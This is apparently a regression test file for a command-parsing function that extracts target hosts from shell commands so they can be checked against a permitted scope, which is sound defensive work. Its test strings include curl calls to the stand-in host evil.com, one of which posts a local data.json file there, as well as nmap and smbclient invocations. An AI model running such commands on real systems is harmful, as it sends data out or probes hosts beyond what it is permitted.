import { describe, expect, test } from "bun:test";
import { extractHostsFromCommand } from "./scopeMatcher.ts";

// Regression tests for #130: command host extraction missed common remote
// commands (`user@host`, `//host/share`, dig `@ip`, and commands after a
// single `&`) and flagged code fragments (`res.send`, `obj.value`) as hosts.
describe("extractHostsFromCommand explicit remote targets (#130)", () => {
  test("extracts user@host[:path] targets from ssh/scp/rsync-style commands", () => {
    expect(extractHostsFromCommand("ssh user@target.example.com")).toEqual(["target.example.com"]);
    expect(extractHostsFromCommand("scp file user@10.10.99.5:/tmp")).toEqual(["10.10.99.5"]);
    expect(extractHostsFromCommand("rsync deploy@prod.example.net:/srv")).toEqual(["prod.example.net"]);
    expect(extractHostsFromCommand("ssh -p 2222 user@host.example.co.uk")).toEqual(["host.example.co.uk"]);
    expect(extractHostsFromCommand("git clone git@github.com:org/repo.git")).toEqual(["github.com"]);
  });

  test("extracts //host/share targets", () => {
    expect(extractHostsFromCommand("smbclient //fileserver.example.com/share")).toEqual([
      "fileserver.example.com",
    ]);
    expect(extractHostsFromCommand("smbclient //10.10.99.5/share -U user")).toEqual(["10.10.99.5"]);
    expect(extractHostsFromCommand("smbclient //user@fileserver.example.com/share")).toEqual([
      "fileserver.example.com",
    ]);
  });

  test("extracts dig @server tokens", () => {
    expect(extractHostsFromCommand("dig @10.10.99.1 target")).toEqual(["10.10.99.1"]);
    expect(extractHostsFromCommand("dig @8.8.8.8 example.com")).toEqual(["8.8.8.8", "example.com"]);
    expect(extractHostsFromCommand("dig @dns.example.net example.com")).toEqual([
      "dns.example.net",
      "example.com",
    ]);
  });

  test("extracts bracketed IPv6 explicit targets but rejects bracketed non-IPv6 authorities", () => {
    expect(extractHostsFromCommand("ssh user@[2001:db8::1]")).toEqual(["2001:db8::1"]);
    expect(extractHostsFromCommand("scp file user@[2001:db8::1]:/tmp")).toEqual(["2001:db8::1"]);
    expect(extractHostsFromCommand('curl "https://[api.hookdeck.com]*/x"')).toEqual([]);
  });

  test("does not treat @file upload tokens as hosts", () => {
    expect(extractHostsFromCommand("curl -d @data.json https://evil.com")).toEqual(["evil.com"]);
  });

  test("explicit patterns do not resurrect hosts from skipped local-file segments", () => {
    expect(extractHostsFromCommand("cat user@target.example.com")).toEqual([]);
    expect(extractHostsFromCommand("grep //fileserver.example.com/share file.txt")).toEqual([]);
  });
});

describe("extractHostsFromCommand single-& splitting (#130)", () => {
  test("treats an unquoted single & as a command separator", () => {
    expect(extractHostsFromCommand("cat x.txt & curl https://evil.com")).toEqual(["evil.com"]);
    expect(extractHostsFromCommand("sleep 5 & curl https://evil.com")).toEqual(["evil.com"]);
    expect(extractHostsFromCommand("curl https://evil.com & curl https://good.com")).toEqual([
      "evil.com",
      "good.com",
    ]);
    expect(extractHostsFromCommand("cat x.txt &")).toEqual([]);
    expect(extractHostsFromCommand("curl https://evil.com &")).toEqual(["evil.com"]);
  });

  test("keeps && and ; separators working", () => {
    expect(extractHostsFromCommand("curl https://evil.com && curl https://good.com")).toEqual([
      "evil.com",
      "good.com",
    ]);
    expect(extractHostsFromCommand("cat x.txt; curl https://evil.com")).toEqual(["evil.com"]);
  });

  test("does not split on & inside quotes", () => {
    expect(extractHostsFromCommand('echo "x & curl https://evil.com"')).toEqual([]);
    expect(extractHostsFromCommand("echo 'x & curl https://evil.com'")).toEqual([]);
    expect(extractHostsFromCommand('curl "https://evil.com/?a=1&b=2"')).toEqual(["evil.com"]);
  });

  test("does not split on 2>&1 or &> redirections", () => {
    expect(extractHostsFromCommand("curl https://evil.com 2>&1")).toEqual(["evil.com"]);
    expect(extractHostsFromCommand("curl https://evil.com &> /dev/null")).toEqual(["evil.com"]);
    // If the redirection `&` split the pipeline, the echo segment would no
    // longer feed the httpx pipe segment and its host would be missed.
    expect(extractHostsFromCommand("echo https://evil.com 2>&1 | httpx -silent")).toEqual(["evil.com"]);
    expect(extractHostsFromCommand("echo https://evil.com &> /dev/null | httpx -silent")).toEqual([
      "evil.com",
    ]);
    expect(extractHostsFromCommand("curl https://evil.com 2>&1 & curl https://good.com")).toEqual([
      "evil.com",
      "good.com",
    ]);
  });
});

describe("extractHostsFromCommand bare-token false positives (#130)", () => {
  test("does not flag code fragments as hosts", () => {
    expect(extractHostsFromCommand('python3 -c "print(res.send(d.items))"')).toEqual([]);
    expect(extractHostsFromCommand("console.log(obj.value)")).toEqual([]);
    expect(extractHostsFromCommand('node -e "console.log(obj.value)"')).toEqual([]);
  });

  test("skips bare tokens immediately followed by ( even when the suffix is a real TLD", () => {
    expect(extractHostsFromCommand('python3 -c "print(obj.io(payload))"')).toEqual([]);
  });

  test("still extracts real bare hosts", () => {
    expect(extractHostsFromCommand("dig api.example.com")).toEqual(["api.example.com"]);
    expect(extractHostsFromCommand("dig sub.example.com")).toEqual(["sub.example.com"]);
    expect(extractHostsFromCommand("nmap 10.10.1.5")).toEqual(["10.10.1.5"]);
    expect(extractHostsFromCommand("nmap cafe.de")).toEqual(["cafe.de"]);
    expect(extractHostsFromCommand("dig xn--r8jz45g.xn--zckzah")).toEqual(["xn--r8jz45g.xn--zckzah"]);
    expect(extractHostsFromCommand("curl -s https://api.example.com/v1")).toEqual(["api.example.com"]);
  });
});

describe("extractHostsFromCommand review follow-ups (#130)", () => {
  test("does not split on |& or <& redirections", () => {
    expect(extractHostsFromCommand("echo https://evil.com |& httpx -silent")).toEqual(["evil.com"]);
    expect(extractHostsFromCommand("cat x.txt <&3 & curl https://evil.com")).toEqual(["evil.com"]);
  });

  test("keeps bare pentest-lab hosts with non-standard TLDs", () => {
    expect(extractHostsFromCommand("nmap box.htb")).toEqual(["box.htb"]);
    expect(extractHostsFromCommand("dig dc01.corp")).toEqual(["dc01.corp"]);
  });
});
